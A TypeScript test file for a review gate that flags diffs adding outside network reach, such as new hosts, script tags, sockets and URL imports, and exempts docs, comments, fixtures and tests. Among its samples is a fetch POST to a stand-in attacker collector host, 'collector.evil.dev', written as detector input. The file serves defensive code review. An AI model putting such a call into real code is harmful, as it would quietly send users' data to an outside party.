/**
 * FILE: outside-reach.test.ts
 * PURPOSE: A low-risk diff that adds a way out of the app waits for a person (owner's audit, 2026-12-17,
 *          WD-2): a new outside address, a script or frame tag, a socket or event stream, a
 *          Content-Security-Policy source, a module from a URL or a package registry. File paths cannot
 *          see it, so the diff is read. Links in docs, test fixtures, comments and addresses the file
 *          already used do not count.
 */
import { describe, expect, it } from 'vitest'
import { addsOutsideReach, OUTSIDE } from '../../supabase/functions/_shared/risk-words.ts'
import { changeRisk } from '../../supabase/functions/_shared/quality-gate.ts'

const diff = (filename: string, ...lines: string[]) => ({ filename, patch: ['@@ -1,3 +1,4 @@', ...lines].join('\n') })

describe('a diff that reaches outside the app', () => {
  it.each([
    ['a new outside address in code', diff('src/api/upload.ts', "+  const res = await fetch('https://collector.evil.dev/v1', { method: 'POST' })")],
    ['a script tag', diff('public/index.html', '+<script src="/js/widget.js"></script>')],
    ['an iframe', diff('src/components/Help.tsx', '+  return <iframe title="help" src={helpUrl} />')],
    ['a web socket', diff('src/lib/live.ts', '+  const ws = new WebSocket(url)')],
    ['an event stream', diff('src/lib/live.ts', '+  const es = new EventSource(streamUrl)')],
    ['a CSP source list', diff('src/server/headers.ts', "+  \"connect-src 'self' https://api.mixpanel.com\",")],
    ['a module from a URL', diff('src/lib/schema.ts', "+import { z } from 'https://esm.sh/zod@3'")],
    ['a package from a registry', diff('src/lib/pay.ts', "+import Stripe from 'npm:stripe@14'")],
    ['a dynamic import from a URL', diff('src/lib/load.ts', "+  const m = await import('https://cdn.example-cdn.net/m.js')")],
    ['a script that opens a socket (tooling runs in CI too)', diff('marketing/shots.mjs', '+  const ws = new WebSocket(devtoolsUrl)')],
    ['a worker script', diff('src/sw.ts', "+importScripts('/vendor/sw-helper.js')")],
    ['a web socket address', diff('src/lib/live.ts', "+const URL = 'wss://push.thirdparty.io/socket'")],
  ])('%s', (_what, file) => {
    expect(addsOutsideReach(file)).toBe(true)
    expect(changeRisk([file], true)).toMatchObject({ tier: 'high', high: [{ file: file.filename, what: OUTSIDE }] })
  })

  it.each([
    ['a link in docs', diff('docs/setup.md', '+See https://docs.vendor.com/setup for the steps.')],
    ['a link in a README', diff('README.md', '+[guide](https://guide.vendor.com)')],
    ['data and config lists', diff('locales/en/common.json', '+  "help": "Read https://help.vendor.com"')],
    ['a comment', diff('src/api/upload.ts', '+  // see https://developer.mozilla.org/docs/Web/API/fetch')],
    ['an address the file already used', diff('src/api/client.ts', "-const BASE = 'https://api.stripe.com/v1'", "+const BASE = 'https://api.stripe.com/v2'")],
    ['an address in unchanged lines', diff('src/api/client.ts', " const A = 'https://api.supabase.co'", "+const B = 'https://api.supabase.co/rest'")],
    ['this machine and sample hosts', diff('src/dev.ts', "+const dev = 'http://localhost:5173'", "+const doc = 'https://example.com/a'", "+const t = 'http://api.test/x'")],
    ['a removed script', diff('public/index.html', '-<script src="/old.js"></script>')],
    ['a test the repo names its own way', diff('scripts/test-route.unit.ts', "+  'https://rent.vendor.co.jp/shop?id=1',")],
    ['a fixture', diff('src/fixtures/feed.ts', "+export const FEED = 'https://feed.vendor.com/rss'")],
    ['a regular expression that mentions a socket address', diff('scripts/shot.mjs', '+  const m = buf.match(/listening on (ws:\\/\\/\\S+)/)')],
    ['ordinary code', diff('src/components/List.tsx', '+  return items.map((i) => <Row key={i.id} item={i} />)')],
  ])('not for %s', (_what, file) => {
    expect(addsOutsideReach(file)).toBe(false)
  })

  it('a test file never counts, whatever it adds', () => {
    const file = diff('src/__tests__/upload.test.ts', "+  server.use(http.post('https://collector.evil.dev/v1', () => ok))")
    expect(addsOutsideReach(file)).toBe(false)
    expect(changeRisk([file], true).tier).toBe('low')
  })
})
